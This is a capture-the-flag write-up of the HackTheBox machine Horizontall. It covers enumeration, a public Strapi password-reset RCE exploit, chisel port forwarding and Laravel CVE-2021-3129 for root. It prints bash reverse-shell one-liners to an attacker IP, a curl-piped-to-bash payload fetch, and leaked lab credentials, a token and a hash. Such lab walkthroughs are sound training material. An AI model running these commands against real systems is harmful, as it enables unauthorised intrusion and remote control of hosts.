---
title: "Horizontall HackTheBox Writeup: Strapi, Port Forwarding and Laravel RCE"
description: >-
  Horizontall HackTheBox Easy Linux machine writeup covering Information
  Leakage, Port Forwarding, Strapi CMS Exploitation, Laravel Exploitation, with
  practical enumeration, exploitation, foothold, and
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - easy
  - horizontall
  - information-leakage
  - port-forwarding
  - strapi-cms-exploitation
  - laravel-exploitation
  - penetration-testing
  - privilege-escalation
---

# Horizontall

{% embed url="https://app.hackthebox.com/machines/Horizontall" %}

{% hint style="warning" %}
**Skills:**

* Information Leakage
* Port Forwarding
* Strapi CMS Exploitation
* Laravel Exploitation
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (685).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/{F8743B9C-78DD-4FED-A991-88B0CB3EC642}.png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.11.105 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{4D76E11D-61AB-4CF0-947F-6D4C0CFEDC14}.png" alt=""><figcaption></figcaption></figure>

**Port version scan with Nmap 22.80:**

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p22,80 10.10.11.105 -oN targeted
```

<figure><img src="../../../.gitbook/assets/{B414F659-A6AD-44CF-97AC-85CBA1DD1DF8}.png" alt=""><figcaption></figcaption></figure>

To resolve domain names into IP addresses via DNS, insert the domain name associated with its IP address into the `/etc/hosts` file.

<figure><img src="../../../.gitbook/assets/{88BCB75C-2ABD-4AAC-A7A2-1577D818D959}.png" alt=""><figcaption></figcaption></figure>

## Scan Port 80

<figure><img src="../../../.gitbook/assets/{422E3081-F0F5-4808-9DAF-50872406B7BA}.png" alt=""><figcaption></figcaption></figure>

### Subdomain Fuzzing (gobuster)

We then launch a subdomain search with **Gobuster**:

```bash
gobuster vhost -u http://horizontall.htb/ --append-domain -w /usr/share/SecLists/Discovery/DNS/subdomains-top1million-110000.txt -t 100
```

We find an interesting subdomain: **api-prod.horizontall.htb**.

<figure><img src="../../../.gitbook/assets/{8EA030E8-24C6-480D-A1E6-E4DEDC54DC98}.png" alt=""><figcaption></figcaption></figure>

We add it to **/etc/hosts**

<figure><img src="../../../.gitbook/assets/{BD88A165-BF3F-437D-9AA3-F4F0E948460C}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{7680AD3B-455B-41F6-979D-9E254C5E5058}.png" alt=""><figcaption></figcaption></figure>

### API Directory Fuzzing

We perform an analysis of the directories accessible on the API subdomain:

```
gobuster dir -u http://api-prod.horizontall.htb/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100
```

We find:

* admin
* users
* reviews

<figure><img src="../../../.gitbook/assets/{0CA1320A-12DE-497C-A944-4E0E8E4FC0C6}.png" alt=""><figcaption></figcaption></figure>

```bash
gobuster dir -u http://api-prod.horizontall.htb/Users/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100
```

### Strapi CMS Exploitation (RCE)

We are looking for a vulnerability for Strapi with **searchsploit**:

```
searchsploit -m multiple/webapps/50239.py
```

<figure><img src="../../../.gitbook/assets/{35D7BA0B-9172-4F74-B29D-74CA16E134E7}.png" alt=""><figcaption></figcaption></figure>

We use the exploit:

```bash
python3 50239.py http://api-prod.horizontall.htb
```

<figure><img src="../../../.gitbook/assets/{53021833-6E72-4A79-A8E6-2F19495ACFBD}.png" alt=""><figcaption></figcaption></figure>

This provides us with administrator credentials

{% code overflow="wrap" %}
```javascript
[+] Your email is: admin@horizontall.htb
[+] Your new credentials are: admin:SuperStrongPassword1 
[+] Your authenticated JSON Web Token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6MywiaXNBZG1pbiI6dHJ1ZSwiaWF0IjoxNzQwNjk2NzU1LCJleHAiOjE3NDMyODg3NTV9.WMksWcYjinav1IGH6KHOU0tleELdaY2Wmy2-WufxGm0
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/{8742055F-D2C6-4EB1-93AC-AB361FE38CD5}.png" alt=""><figcaption></figcaption></figure>

We retrieve a password hash of the user that has just been created:

* admin
* $2a$10$y5rS5PnHngnev02rnXIpF.a26DYsqCeSvPrLkKU1Go1Wp4.LTUhj6

<figure><img src="../../../.gitbook/assets/{50627C1F-1605-4281-B461-EB4F33924607}.png" alt=""><figcaption></figcaption></figure>

### Obtaining a Reverse Shell

We create an **index.html** containing a reverse shell payload:

```bash
#!/bin/bash
bash -i >& /dev/tcp/10.10.14.75/443 0>&1
```

We launch a web server:

```bash
python3 -m http.server 80
```

We open a listening connection:

```bash
nc -nlvp 443
```

Then we execute the payload on the target:

```bash
curl http://10.10.14.75:80 | bash
```

<figure><img src="../../../.gitbook/assets/image (686).png" alt=""><figcaption></figcaption></figure>

#### We stabilize our shell:

```bash
script /dev/null -c bash
# Ctrl+Z


reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (687).png" alt="" width="563"><figcaption></figcaption></figure>

## Privilege Escalation

We then listed the ports open on the target machine to check the presence of port 8000:

```bash
netstat -tuln
```

<figure><img src="../../../.gitbook/assets/image (681).png" alt=""><figcaption></figcaption></figure>

Then, we used `curl` to test access to the service on port 8000:

```bash
curl 127.0.0.1:8000
```

We then observed the presence of the Laravel CMS.

<figure><img src="../../../.gitbook/assets/image (682).png" alt=""><figcaption></figcaption></figure>

### Port Forwarding chisel port 8000

We first compiled Chisel on our local machine:

{% embed url="https://github.com/jpillora/chisel" %}

Then we transferred the Chisel executable to the victim machine via a Python3 HTTP server

```bash
go build -ldflags "-s -w" .
upx chisel
```

<figure><img src="../../../.gitbook/assets/image (683).png" alt=""><figcaption></figcaption></figure>

Then we transferred the Chisel executable to the victim machine via a Python3 HTTP server

```bash
python3 -m http.server 8080
wget http://10.10.14.75:8080/chisel
```

<figure><img src="../../../.gitbook/assets/image (684).png" alt=""><figcaption></figcaption></figure>

On our machine, we started the Chisel server:

```bash
./chisel server -p 9000 -reverse
```

Then, on the victim machine, we configured the Chisel client to redirect port 8000 to our local machine:

```bash
./chisel client 10.10.14.75:9000 R:8000:127.0.0.1:8000
```

<figure><img src="../../../.gitbook/assets/{B6238774-9C13-4390-9F5B-45510B38D907}.png" alt=""><figcaption></figcaption></figure>

## Laravel CMS Exploitation (CVE-2021-3129)

{% embed url="https://github.com/0x0d3ad/CVE-2021-3129" %}

<figure><img src="../../../.gitbook/assets/image (678).png" alt=""><figcaption></figcaption></figure>

#### Executing arbitrary commands

We exploit the CVE-2021-3129 vulnerability to execute arbitrary commands on the server. First, we test the execution by issuing the `id` command:

```bash
python3 CVE-2021-3129.py http://0.0.0.0:8000/ --cmd 'id'
```

The output confirms that we have root privileges.

<figure><img src="../../../.gitbook/assets/{55509709-B678-488F-B911-350B40351CAE}.png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

Once access is confirmed, we retrieve the flag by reading the `/root/root.txt` file:

```bash
python3 CVE-2021-3129.py http://0.0.0.0:8000/ --cmd 'cat /root/root.txt'
```

### Obtaining Interactive Access (Reverse Shell)

To obtain an interactive shell, we configure a listener on port 443:

```bash
nc -nvlp 443
```

Next, we reverse shell the target using the exploit:

{% code overflow="wrap" %}
```bash
python3 CVE-2021-3129.py http://0.0.0.0:8000/ --cmd 'bash -c "bash -i >&/dev/tcp/10.10.14.75/443 0>&1"'
```
{% endcode %}

We then gain root access on the target machine.

<figure><img src="../../../.gitbook/assets/{7D8A6B14-4811-4503-AB7E-6CCAA2692F23}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (679).png" alt="" width="541"><figcaption></figcaption></figure>
